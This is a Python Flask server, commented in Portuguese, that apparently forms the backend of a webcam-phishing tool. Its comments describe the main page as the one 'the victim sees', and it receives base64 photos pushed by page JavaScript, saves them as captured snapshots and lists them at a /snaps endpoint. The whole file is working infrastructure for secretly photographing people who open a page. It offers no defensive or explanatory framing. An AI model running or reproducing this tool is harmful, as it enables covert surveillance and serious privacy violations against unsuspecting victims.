# server.py - Backend que recebe as fotos e serve o painel

from flask import Flask, request, render_template, jsonify
import os
import base64
from datetime import datetime

app = Flask(__name__)

# Pasta onde as fotos vão ser salvas
SNAP_FOLDER = 'snaps'
os.makedirs(SNAP_FOLDER, exist_ok=True)

# Rota principal - a página que a vítima vê
@app.route('/')
def index():
    return render_template('index.html')

# Rota que recebe a foto enviada pelo JavaScript
@app.route('/upload', methods=['POST'])
def upload_snapshot():
    try:
        data = request.json
        image_data = data['image']
        
        # Remove o cabeçalho "data:image/png;base64,"
        if ',' in image_data:
            image_data = image_data.split(',')[1]
        
        # Salva a foto com timestamp
        filename = f"snap_{datetime.now().strftime('%Y%m%d_%H%M%S')}.png"
        filepath = os.path.join(SNAP_FOLDER, filename)
        
        with open(filepath, 'wb') as f:
            f.write(base64.b64decode(image_data))
        
        print(f"[!] Foto capturada! Salva em: {filepath}")
        return jsonify({'status': 'success'}), 200
    
    except Exception as e:
        print(f"[!] Erro: {e}")
        return jsonify({'status': 'error'}), 500

# Rota do Seek - lista as fotos capturadas
@app.route('/snaps')
def list_snaps():
    snaps = os.listdir(SNAP_FOLDER)
    return jsonify({'snaps': snaps})

if __name__ == '__main__':
    print("[+] Servidor rodando em http://localhost:5000")
    app.run(host='0.0.0.0', port=5000, debug=False)